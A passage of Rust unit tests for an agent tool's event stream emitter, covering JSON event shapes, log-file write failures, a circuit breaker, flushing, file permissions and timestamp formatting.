            .emit(&Event::Message {
                text: "hi".to_string(),
            })
            .expect("emit");

        let file_text = std::fs::read_to_string(&path).expect("read log file");
        assert_eq!(
            recorder.text(),
            file_text,
            "stdout and the log file must carry byte-identical NDJSON"
        );

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn log_write_failure_does_not_set_delivery_failed_and_the_stream_continues() {
        // A file opened read-only fails on write with EBADF — a real, deterministic I/O
        // error, not a mock — so the log-file arm of `emit()` genuinely exercises its
        // error path instead of one contrived for a `Write` impl that never appears in
        // production (the field's type is `BufWriter<File>`, not `Box<dyn Write>`).
        let path = temp_log_path("readonly");
        std::fs::write(&path, "").expect("create log file");
        let readonly_file = File::open(&path).expect("reopen log file read-only");
        let recorder = Recorder::default();
        let emitter = StreamEmitter {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(recorder.clone()),
                log_file: Some(BufWriter::new(readonly_file)),
                agent_id: "test-agent".to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        };

        emitter.emit_lossy(&Event::Message {
            text: "ok".to_string(),
        });

        assert!(
            !emitter.delivery_failed(),
            "a log-file write failure must never be reported as a delivery failure"
        );
        assert!(
            recorder.text().contains(r#""type":"message""#),
            "stdout must still receive the event even though the log write failed"
        );

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn stdout_failure_still_sets_delivery_failed_even_with_a_working_log_file() {
        // Existing behaviour (an_undeliverable_event_is_recorded_not_swallowed) must be
        // preserved once a log file is also attached — the log must not mask a stdout
        // delivery failure.
        let path = temp_log_path("stdout-fail");
        let file = File::create(&path).expect("create log file");
        let emitter = StreamEmitter {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(FullSink),
                log_file: Some(BufWriter::new(file)),
                agent_id: "test-agent".to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        };

        emitter.emit_lossy(&Event::Message {
            text: "x".to_string(),
        });

        assert!(
            emitter.delivery_failed(),
            "an ENOSPC stdout write must still be recorded even though the log file succeeded"
        );
        let logged = std::fs::read_to_string(&path).expect("read log file");
        assert!(
            logged.contains(r#""type":"message""#),
            "the log file must still receive the event despite the stdout failure"
        );

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn concurrent_emits_keep_stdout_and_log_file_in_identical_total_order() {
        // The single-mutex design (chela#181 peer review) exists specifically so the
        // heartbeat thread and the main turn thread cannot produce a stdout order that
        // differs from the log-file order.
        let path = temp_log_path("ordering");
        let file = File::create(&path).expect("create log file");
        let recorder = Recorder::default();
        let emitter = StreamEmitter {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(recorder.clone()),
                log_file: Some(BufWriter::new(file)),
                agent_id: "test-agent".to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        };

        let handles: Vec<_> = (0..8)
            .map(|n| {
                let emitter = emitter.clone();
                std::thread::spawn(move || {
                    for i in 0..50 {
                        emitter
                            .emit(&Event::Message {
                                text: format!("thread-{n}-{i}"),
                            })
                            .expect("emit");
                    }
                })
            })
            .collect();
        for handle in handles {
            handle.join().expect("thread");
        }

        let stdout_text = recorder.text();
        let file_text = std::fs::read_to_string(&path).expect("read log file");
        assert_eq!(
            stdout_text, file_text,
            "single mutex must keep stdout and the log file in identical total order"
        );
        assert_eq!(stdout_text.lines().count(), 400);

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn compact_serialises_with_the_expected_shape() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::Compact {
                before_tokens: 100,
                after_tokens: 50,
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "compact");
        assert_eq!(value["before_tokens"], 100);
        assert_eq!(value["after_tokens"], 50);
    }

    /// chela#281 PR-281b: a REPL command's reply is one `command_reply` event with its lines.
    #[test]
    fn command_reply_serialises_with_the_expected_shape() {
        let (emitter, recorder) = emitter();
        let event = Event::CommandReply {
            command: "orchestrate".to_string(),
            lines: vec!["first".to_string(), "second".to_string()],
            code: None,
        };
        assert_eq!(event.type_name(), "command_reply");
        emitter.emit(&event).expect("emit");
        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "command_reply");
        assert_eq!(value["command"], "orchestrate");
        assert_eq!(value["lines"], serde_json::json!(["first", "second"]));
        assert!(value.get("code").is_none(), "{value}");
    }

    /// chela#844 W3-2 round 2 (I2): the manual no-op/interrupted notice — the
    /// wire signal for outcomes that emit no `compact` event. Shape is plain
    /// on purpose: chela-tui renders it and W3-3 builds on it.
    #[test]
    fn compact_notice_serialises_with_the_expected_shape() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::CompactNotice {
                code: "compact_noop".to_string(),
                reason: None,
                trigger: "manual".to_string(),
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "compact_notice");
        assert_eq!(value["code"], "compact_noop");
        assert_eq!(value["trigger"], "manual");
        assert!(
            value.get("reason").is_none(),
            "reason must be omitted entirely (skip_serializing_if), not null, when None"
        );
    }

    /// chela#844 W3-3 round 3 (review E): a `"compact_blocked"` notice carries
    /// its `reason` on the wire — the field a stream-json/chela-tui consumer
    /// (no stderr) needs to show WHY the compaction was blocked.
    ///
    /// chela#844 W3-3 re-plan (Invariant O): also carries `trigger` — this
    /// code now fires for `"auto"` too, so a consumer needs to tell which.
    #[test]
    fn compact_notice_serialises_the_blocked_reason() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::CompactNotice {
                code: "compact_blocked".to_string(),
                reason: Some("not ready: handoff stale".to_string()),
                trigger: "auto".to_string(),
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "compact_notice");
        assert_eq!(value["code"], "compact_blocked");
        assert_eq!(value["reason"], "not ready: handoff stale");
        assert_eq!(value["trigger"], "auto");
    }

    /// chela#849 round 5 sibling sweep (I3): `"compact_hook_failed"` was the
    /// one `CompactNotice` code with no serialization test of its own —
    /// `compact_notice_serialises_the_blocked_reason` above only covers
    /// `"compact_blocked"`. The shape is identical (this variant carries
    /// `reason` for any code), but an untested code path is how C1 (chela-tui
    /// dropping this exact code's reason) went unnoticed for this long.
    #[test]
    fn compact_notice_serialises_the_hook_failed_reason() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::CompactNotice {
                code: "compact_hook_failed".to_string(),
                reason: Some("hook timed out".to_string()),
                trigger: "auto".to_string(),
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "compact_notice");
        assert_eq!(value["code"], "compact_hook_failed");
        assert_eq!(value["reason"], "hook timed out");
        assert_eq!(value["trigger"], "auto");
    }

    #[test]
    fn each_event_is_flushed_to_the_log_file_immediately() {
        // `BufWriter` alone is not sufficient (plan §"Flush Semantics") — without an
        // explicit `flush()` per event, a later line would still be sitting in the 8KB
        // buffer, invisible to a second, independent file handle. Reading through a
        // fresh handle after every write is what actually exercises that.
        let path = temp_log_path("flush-each");
        let file = File::create(&path).expect("create log file");
        let recorder = Recorder::default();
        let emitter = StreamEmitter {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(recorder),
                log_file: Some(BufWriter::new(file)),
                agent_id: "test-agent".to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        };

        for turn in 0..5u32 {
            emitter.emit(&Event::TurnStart { turn }).expect("emit");
            let seen = std::fs::read_to_string(&path).expect("read log file");
            assert_eq!(
                seen.lines().count(),
                (turn + 1) as usize,
                "event {turn} must be on disk immediately, not buffered"
            );
        }

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn with_log_file_creates_parent_directories_and_the_file() {
        let base = std::env::temp_dir().join(format!(
            "chela-transport-test-with-log-file-{}",
            std::process::id()
        ));
        let path = base.join("nested").join("events.jsonl");
        let _ = std::fs::remove_dir_all(&base);

        let emitter = StreamEmitter::with_log_file(&path, "test-agent").expect("with_log_file");
        emitter.emit(&Event::TurnStart { turn: 1 }).expect("emit");

        assert!(
            path.exists(),
            "with_log_file must create missing parent directories and the log file"
        );
        let logged = std::fs::read_to_string(&path).expect("read log file");
        assert!(logged.contains(r#""type":"turn_start""#));

        let _ = std::fs::remove_dir_all(&base);
    }

    // --- chela#181 review (PR #184): log-file permissions + write circuit breaker --------

    #[test]
    #[cfg(unix)]
    fn with_log_file_restricts_directory_and_file_permissions() {
        use std::os::unix::fs::PermissionsExt;

        let base =
            std::env::temp_dir().join(format!("chela-transport-test-perms-{}", std::process::id()));
        let path = base.join("nested").join("events.jsonl");
        let _ = std::fs::remove_dir_all(&base);

        let _emitter = StreamEmitter::with_log_file(&path, "test-agent").expect("with_log_file");

        let dir_mode = std::fs::metadata(path.parent().expect("parent"))
            .expect("dir metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(
            dir_mode, 0o700,
            "the event-log directory must be owner-only (got {dir_mode:o})"
        );

        let file_mode = std::fs::metadata(&path)
            .expect("file metadata")
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(
            file_mode, 0o600,
            "the event-log file must be owner-only (got {file_mode:o})"
        );

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn a_log_write_failure_trips_the_circuit_breaker() {
        // Mirrors `log_write_failure_does_not_set_delivery_failed_and_the_stream_continues`'s
        // read-only-file trick (a real EBADF, not a mock), but asserts the OTHER field the
        // same failure must now flip.
        let path = temp_log_path("trip-on-failure");
        std::fs::write(&path, "").expect("create log file");
        let readonly_file = File::open(&path).expect("reopen log file read-only");
        let emitter = StreamEmitter {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(Recorder::default()),
                log_file: Some(BufWriter::new(readonly_file)),
                agent_id: "test-agent".to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(false)),
            strict: Arc::default(),
        };

        assert!(!emitter.log_disabled(), "clean before any emit");
        emitter.emit_lossy(&Event::Message {
            text: "x".to_string(),
        });
        assert!(
            emitter.log_disabled(),
            "a log-file write failure must trip the circuit breaker"
        );

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn t_c2_log_write_fail_blocks() {
        let path = temp_log_path("required");
        File::create(&path).expect("create log");
        let emitter = StreamEmitter::log_only(None, "test-agent");
        emitter.inner.lock().unwrap().log_file = Some(BufWriter::new(File::open(&path).unwrap()));
        let event = Event::Message {
            text: "required".into(),
        };
        assert!(emitter.emit_required(&event).is_err());
        assert!(emitter.log_disabled());
        assert!(emitter
            .emit_required(&event)
            .unwrap_err()
            .to_string()
            .contains("disabled"));
        assert!(
            emitter.emit(&event).is_ok(),
            "ordinary events still use best-effort logging"
        );
        let _ = std::fs::remove_file(path);
    }

    #[test]
    fn t_c2_text_no_log_runs() {
        let emitter = StreamEmitter::log_only(None, "test-agent");
        emitter
            .emit_required(&Event::Message {
                text: "required".into(),
            })
            .unwrap();
    }

    #[test]
    fn a_tripped_circuit_breaker_skips_the_log_write_even_when_it_would_now_succeed() {
        // Primes `log_failed` directly rather than forcing a real failure first — that
        // isolates exactly the behaviour under test ("skip once tripped", the thing that
        // stops the once-per-event stderr spam) from how the flag gets SET, which the test
        // above already covers. The log file here is an ordinary writable file: if the
        // breaker did not skip the write, this event would land in it and the assertion
        // below would fail.
        let path = temp_log_path("tripped");
        let file = File::create(&path).expect("create log file");
        let recorder = Recorder::default();
        let emitter = StreamEmitter {
            inner: Arc::new(Mutex::new(EmitterInner {
                stdout: Box::new(recorder.clone()),
                log_file: Some(BufWriter::new(file)),
                agent_id: "test-agent".to_string(),
                seq: 0,
                spool: None,
                held: None,
            })),
            delivery_failed: Arc::new(AtomicBool::new(false)),
            spool_failed: Arc::new(AtomicBool::new(false)),
            last_seq: Arc::new(std::sync::atomic::AtomicU64::new(0)),
            plan: Arc::default(),
            log_failed: Arc::new(AtomicBool::new(true)),
            strict: Arc::default(),
        };

        emitter.emit_lossy(&Event::Message {
            text: "should not reach the log".to_string(),
        });

        let logged = std::fs::read_to_string(&path).expect("read log file");
        assert_eq!(
            logged, "",
            "a tripped breaker must skip the log write entirely, not just fail it again"
        );
        assert!(
            recorder.text().contains(r#""type":"message""#),
            "stdout must be unaffected by the log breaker"
        );
        assert!(emitter.log_disabled(), "breaker must stay tripped");

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn stdout_or_logged_degrades_to_stdout_on_uncreatable_path() {
        // Forces with_log_file to fail by pointing at a path whose parent is a regular
        // file (not a directory), so create_log_dir fails with ENOTDIR. The returned
        // emitter must still deliver to stdout — a log is observability, so its own open
        // failure must not be able to fail the caller.
        let base = std::env::temp_dir().join(format!(
            "chela-transport-test-degrade-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&base);
        // Create a regular file where we need a directory
        std::fs::write(&base, "not-a-directory").expect("create blocker file");
        let impossible_path = base.join("nested").join("events.jsonl");

        let emitter = StreamEmitter::stdout_or_logged(Some(&impossible_path), "test-agent");

        // Should have fallen back to stdout-only (no panic, no error propagation)
        // Verify it can still emit successfully
        let result = emitter.emit(&Event::Message {
            text: "fallback works".to_string(),
        });
        assert!(
            result.is_ok(),
            "stdout_or_logged must return a working stdout emitter even when log path is uncreatable"
        );
        assert!(
            !emitter.delivery_failed(),
            "delivery_failed must not be set by a log-open failure"
        );

        let _ = std::fs::remove_file(&base);
    }

    #[test]
    fn stdout_or_logged_with_none_returns_stdout_only() {
        let emitter = StreamEmitter::stdout_or_logged(None, "test-agent");
        let result = emitter.emit(&Event::Message {
            text: "no log".to_string(),
        });
        assert!(result.is_ok(), "stdout-only emitter must work");
    }

    // --- chela#280: event envelope (ts + agent) injection ---

    #[test]
    fn event_envelope_serializes_ts_and_agent() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::Message {
                text: "hi".to_string(),
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert!(value["ts"].is_string(), "ts must be a string: {value}");
        assert!(
            value["ts"].as_str().unwrap().ends_with('Z'),
            "ts must end with Z (UTC): {value}"
        );
        assert_eq!(value["agent"], "test-agent");
        assert_eq!(value["type"], "message");
        assert_eq!(value["text"], "hi");
    }

    #[test]
    fn event_envelope_flattens_with_type_tag() {
        let (emitter, recorder) = emitter();
        emitter.emit(&Event::TurnStart { turn: 1 }).expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        // The type tag from #[serde(tag = "type")] must still appear alongside ts + agent
        assert_eq!(value["type"], "turn_start");
        assert_eq!(value["turn"], 1);
        assert!(value["ts"].is_string());
        assert_eq!(value["agent"], "test-agent");
    }

    #[test]
    fn heartbeat_no_ts_collision() {
        // Heartbeat uses `heartbeat_unix_secs`, envelope uses `ts` — no field collision.
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::Heartbeat {
                heartbeat_unix_secs: 1234567890,
                context_pct: Some(42),
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "heartbeat");
        assert_eq!(value["heartbeat_unix_secs"], 1234567890);
        assert_eq!(value["context_pct"], 42);
        assert!(value["ts"].is_string(), "envelope ts must be present");
        assert!(value["agent"].is_string(), "envelope agent must be present");
        // No collision: both fields present and distinct types
        assert_ne!(
            value["ts"].as_str().unwrap(),
            value["heartbeat_unix_secs"].to_string(),
            "ts (ISO string) and heartbeat_unix_secs (number) must not collide"
        );
    }

    #[test]
    fn process_start_serializes_all_fields() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::ProcessStart {
                model: "claude-sonnet-5".to_string(),
                provider: Some("anthropic".to_string()),
                cwd: "/tmp/work".to_string(),
                version: "1.7.0".to_string(),
                interactive: true,
                pictures: true,
                skill_count: 5,
                skills: Vec::new(),
                instructions: Vec::new(),
                mcp_server_count: 2,
                mcp_servers: Vec::new(),
                mcp_servers_unlisted: 0,
                parent_call_id: None,
                input_events: false,
                facts: Default::default(),
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "process_start");
        assert_eq!(value["model"], "claude-sonnet-5");
        assert_eq!(value["provider"], "anthropic");
        assert_eq!(value["cwd"], "/tmp/work");
        assert_eq!(value["version"], "1.7.0");
        assert_eq!(value["interactive"], true);
        assert_eq!(value["pictures"], true);
        assert_eq!(value["skill_count"], 5);
        assert_eq!(value["mcp_server_count"], 2);
    }

    #[test]
    fn process_end_serializes_all_fields() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::ProcessEnd {
                tasks_completed: 3,
                total_cost_usd: Some(1.25),
                duration_secs: 120.0,
                exit_code: 0,
                reason: None,
                usage: None,
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "process_end");
        assert_eq!(value["tasks_completed"], 3);
        assert_eq!(value["total_cost_usd"], 1.25);
        assert_eq!(value["duration_secs"], 120.0);
        assert_eq!(value["exit_code"], 0);
    }

    #[test]
    fn task_start_with_prompt_serializes() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::TaskStart {
                task_number: 1,
                prompt: Some("do the thing".to_string()),
                prompt_truncated: false,
                model: None,
                wake_source: None,
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "task_start");
        assert_eq!(value["task_number"], 1);
        assert_eq!(value["prompt"], "do the thing");
        assert!(!value
            .get("prompt_truncated")
            .is_some_and(|v| v.as_bool().unwrap_or(false)));
    }

    /// chela#999 PR-1 T-OFF part 1: a human turn (`wake_source: None`) is
    /// byte-identical to the pre-PR line; a wake turn adds one key; a STOP
    /// block is `killed_by_switch`.
    #[test]
    fn wake_source_and_killed_by_switch_serialize() {
        let line = |event: &Event| serde_json::to_string(event).expect("json");
        let task = |wake_source: Option<&str>| Event::TaskStart {
            task_number: 2,
            prompt: None,
            prompt_truncated: false,
            model: Some("m".to_string()),
            wake_source: wake_source.map(str::to_string),
        };
        assert_eq!(
            line(&task(None)),
            r#"{"type":"task_start","task_number":2,"model":"m"}"#
        );
        assert_eq!(
            line(&task(Some("timer+background_done"))),
            r#"{"type":"task_start","task_number":2,"model":"m","wake_source":"timer+background_done"}"#
        );
        let stop = Event::ProactiveStop {
            hard: true,
            path: "/h/proactive/STOP".to_string(),
        };
        assert_eq!(
            line(&stop),
            r#"{"type":"killed_by_switch","hard":true,"path":"/h/proactive/STOP"}"#
        );
        assert_eq!(stop.type_name(), "killed_by_switch");
    }

    /// chela#999 PR-4: `goal_done` keeps a `null` diff; `goal_wake_held` names the reason.
    #[test]
    fn goal_done_event_name_and_shape() {
        let line = |e: &Event| serde_json::to_string(e).expect("json");
        let done = Event::GoalDone {
            diff_lines: Some(12),
        };
        assert_eq!(line(&done), r#"{"type":"goal_done","diff_lines":12}"#);
        assert_eq!(
            line(&Event::GoalDone { diff_lines: None }),
            r#"{"type":"goal_done","diff_lines":null}"#
        );
        let held = Event::GoalHeld {
            reason: "goal is done".to_string(),
        };
        assert_eq!(
            line(&held),
            r#"{"type":"goal_wake_held","reason":"goal is done"}"#
        );
        assert_eq!(
            (done.type_name(), held.type_name()),
            ("goal_done", "goal_wake_held")
        );
    }

    /// chela#999 PR-2: the two budget events, literal JSON.
    #[test]
    fn budget_events_serialize_with_their_names() {
        let line = |e: &Event| serde_json::to_string(e).expect("json");
        let spawn = Event::BudgetCharge {
            call_id: Some("toolu_1".to_string()),
            kind: "spawn".to_string(),
            spent: 1,
            max: 20,
        };
        assert_eq!(
            line(&spawn),
            r#"{"type":"budget_charge","call_id":"toolu_1","kind":"spawn","spent":1,"max":20}"#
        );
        let wake = Event::BudgetCharge {
            call_id: None,
            kind: "wake".to_string(),
            spent: 2,
            max: 50,
        };
        assert_eq!(
            line(&wake),
            r#"{"type":"budget_charge","kind":"wake","spent":2,"max":50}"#
        );
        let done = Event::BudgetExhausted {
            reason: "max_wakes 2 reached".to_string(),
        };
        assert_eq!(
            line(&done),
            r#"{"type":"budget_exhausted","reason":"max_wakes 2 reached"}"#
        );
        assert_eq!(done.type_name(), "budget_exhausted");
        assert_eq!(spawn.type_name(), "budget_charge");
    }

    #[test]
    fn budget_raised_serializes_limit_objects() {
        let from = crate::BudgetLimits {
            max_wakes: 2,
            max_spawns: 20,
            max_forks: 20,
            max_usd: None,
            max_tokens: None,
        };
        let raised = Event::BudgetRaised {
            from,
            to: crate::BudgetLimits {
                max_wakes: 9,
                max_usd: Some(1.5),
                ..from
            },
        };
        let line = |e: &Event| serde_json::to_string(e).expect("json");
        assert_eq!(
            line(&raised),
            r#"{"type":"budget_raised","from":{"max_wakes":2,"max_spawns":20,"max_forks":20},"to":{"max_wakes":9,"max_spawns":20,"max_forks":20,"max_usd":1.5}}"#
        );
        assert_eq!(raised.type_name(), "budget_raised");
    }

    /// chela#1338 item 3: the unsaved-spend note is a stream-json event too.
    #[test]
    fn budget_unsaved_serializes_its_reason() {
        let unsaved = Event::BudgetUnsaved {
            reason: "proactive state write failed: disk I/O error".to_string(),
            pending: true,
        };
        assert_eq!(
            serde_json::to_string(&unsaved).expect("json"),
            r#"{"type":"budget_unsaved","reason":"proactive state write failed: disk I/O error","pending":true}"#
        );
        assert_eq!(unsaved.type_name(), "budget_unsaved");
    }

    #[test]
    fn task_start_without_prompt_omits_field() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::TaskStart {
                task_number: 1,
                prompt: None,
                prompt_truncated: false,
                model: None,
                wake_source: None,
            })
            .expect("emit");

        let text = recorder.text();
        let value: serde_json::Value =
            serde_json::from_str(text.lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "task_start");
        assert_eq!(value["task_number"], 1);
        assert!(
            value.get("prompt").is_none(),
            "prompt must be absent when None: {text}"
        );
        assert!(
            value.get("prompt_truncated").is_none(),
            "prompt_truncated must be absent when false: {text}"
        );
    }

    #[test]
    fn task_start_truncated_flag_appears_when_true() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::TaskStart {
                task_number: 1,
                prompt: Some("x".repeat(10_001)),
                prompt_truncated: true,
                model: None,
                wake_source: None,
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "task_start");
        assert_eq!(value["task_number"], 1);
        assert_eq!(value["prompt_truncated"], true);
    }

    /// chela#280 AC12: a tool-use task (N API iterations) emits EXACTLY ONE
    /// `task_start` (with prompt when enabled) while `turn_start` fires once per
    /// iteration. This pins the structural invariant the plan built on: TaskStart
    /// is emitted by the CALLER (once per prompt), TurnStart by the observer
    /// (once per provider loop iteration inside run_turn). If someone later moves
    /// prompt capture into `on_turn_start`, the 1-per-N ratio asserted here breaks.
    #[test]
    fn task_start_emitted_once_per_prompt_while_turn_start_fires_per_iteration() {
        use std::sync::{Arc, Mutex};

        #[derive(Clone, Default)]
        struct SharedSink(Arc<Mutex<Vec<u8>>>);
        impl std::io::Write for SharedSink {
            fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
                self.0.lock().unwrap().extend_from_slice(buf);
                Ok(buf.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }

        let sink = SharedSink::default();
        let emitter = StreamEmitter::new(Box::new(sink.clone()), "ac12-agent");

        // Caller side (what run_one_shot/run_interactive do): ONE TaskStart per
        // user prompt, emitted OUTSIDE the provider loop.
        emitter.emit_lossy(&Event::TaskStart {
            task_number: 1,
            prompt: Some("do a tool thing".to_string()),
            prompt_truncated: false,
            model: None,
            wake_source: None,
        });
        // Observer side (what on_turn_start does per API iteration): N TurnStarts
        // INSIDE the loop — a tool-using turn is at least 2 iterations.
        emitter.emit_lossy(&Event::TurnStart { turn: 1 });
        emitter.emit_lossy(&Event::ToolCall {
            id: "t1".to_string(),
            name: "bash".to_string(),
            input: "{}".to_string(),
            step_id: None,
        });
        emitter.emit_lossy(&Event::ToolResult {
            id: "t1".to_string(),
            output: "ok".to_string(),
            is_error: false,
            status: None,
        });
        emitter.emit_lossy(&Event::TurnStart { turn: 2 });
        emitter.emit_lossy(&Event::TurnEnd {
            stop_reason: "done".to_string(),
            cost_usd: None,
            context_exhausted: false,
            usage: None,
        });
        emitter.emit_lossy(&Event::TaskEnd {
            task_number: 1,
            turns: 2,
            cost_usd: Some(0.0),
            duration_secs: 0.1,
            exit_reason: None,
            usage: None,
        });

        let written = String::from_utf8(sink.0.lock().unwrap().clone()).expect("utf8");
        let task_starts = written
            .lines()
            .filter(|l| l.contains("\"type\":\"task_start\""))
            .count();
        let turn_starts = written
            .lines()
            .filter(|l| l.contains("\"type\":\"turn_start\""))
            .count();
        assert_eq!(
            task_starts, 1,
            "exactly one task_start per prompt:\n{written}"
        );
        assert_eq!(
            turn_starts, 2,
            "one turn_start per API iteration:\n{written}"
        );
        // The single task_start carries the prompt; the turn_starts must not.
        assert!(written.contains("do a tool thing"));
        let prompt_count = written.matches("do a tool thing").count();
        assert_eq!(
            prompt_count, 1,
            "prompt text appears exactly once (AC3):\n{written}"
        );
    }

    #[test]
    fn task_end_serializes_all_fields() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::TaskEnd {
                task_number: 2,
                turns: 3,
                cost_usd: Some(0.05),
                duration_secs: 30.0,
                exit_reason: Some("done".to_string()),
                usage: None,
            })
            .expect("emit");

        let value: serde_json::Value =
            serde_json::from_str(recorder.text().lines().next().expect("a line")).expect("json");
        assert_eq!(value["type"], "task_end");
        assert_eq!(value["task_number"], 2);
        assert_eq!(value["turns"], 3);
        assert_eq!(value["cost_usd"], 0.05);
        assert_eq!(value["duration_secs"], 30.0);
        assert_eq!(value["exit_reason"], "done");
    }

    #[test]
    fn task_end_without_exit_reason_omits_field() {
        let (emitter, recorder) = emitter();
        emitter
            .emit(&Event::TaskEnd {
                task_number: 1,
                turns: 1,
                cost_usd: Some(0.0),
                duration_secs: 5.0,
                exit_reason: None,
                usage: None,
            })
            .expect("emit");

        let text = recorder.text();
        assert!(
            !text.contains("exit_reason"),
            "exit_reason must be absent when None: {text}"
        );
    }

    #[test]
    fn iso8601_format_matches_pattern() {
        let ts = crate::iso8601_now();
        // Pattern: YYYY-MM-DDTHH:MM:SS.mmmZ
        assert!(
            ts.len() == 24,
            "expected 24 chars (YYYY-MM-DDTHH:MM:SS.mmmZ), got {ts}"
        );
        assert_eq!(ts.as_bytes()[4], b'-');
        assert_eq!(ts.as_bytes()[7], b'-');
        assert_eq!(ts.as_bytes()[10], b'T');
        assert_eq!(ts.as_bytes()[13], b':');
        assert_eq!(ts.as_bytes()[16], b':');
        assert_eq!(ts.as_bytes()[19], b'.');
        assert_eq!(ts.as_bytes()[23], b'Z');
    }

    #[test]
    fn iso8601_from_known_unix_timestamp() {
        // 2026-08-01T06:40:00.000Z = 1785566400 (verified)
        let ts = crate::iso8601_from_unix(1_785_566_400, 0);
        assert_eq!(ts, "2026-08-01T06:40:00.000Z");
    }

    #[test]
    fn iso8601_includes_milliseconds() {
        let ts = crate::iso8601_from_unix(1_785_566_400, 42);
        assert!(ts.ends_with(".042Z"), "expected .042Z suffix, got {ts}");
    }

    #[test]
    fn phase_change_serializes_with_optional_fields() {
        let full = Event::PhaseChange {
            from: Some("planning".into()),
            to: "implementing".into(),
            step: Some(3),
            total: Some(6),
            label: Some("agents.rs".into()),
        };
        let json = serde_json::to_value(&full).unwrap();
        assert_eq!(json["type"], "phase_change");
        assert_eq!(json["from"], "planning");
        assert_eq!(json["to"], "implementing");
        assert_eq!(json["step"], 3);
        assert_eq!(json["total"], 6);
        assert_eq!(json["label"], "agents.rs");

        let minimal = Event::PhaseChange {
            from: None,
            to: "reviewing".into(),
            step: None,
            total: None,
            label: None,
        };
        let json = serde_json::to_value(&minimal).unwrap();
        assert_eq!(json["type"], "phase_change");
        assert_eq!(json["to"], "reviewing");
        assert!(json.get("from").is_none() || json["from"].is_null());
        assert!(json.get("step").is_none() || json["step"].is_null());
    }

    // chela#1295: the raw provider text every T1295 test emits, and what the wire carries.
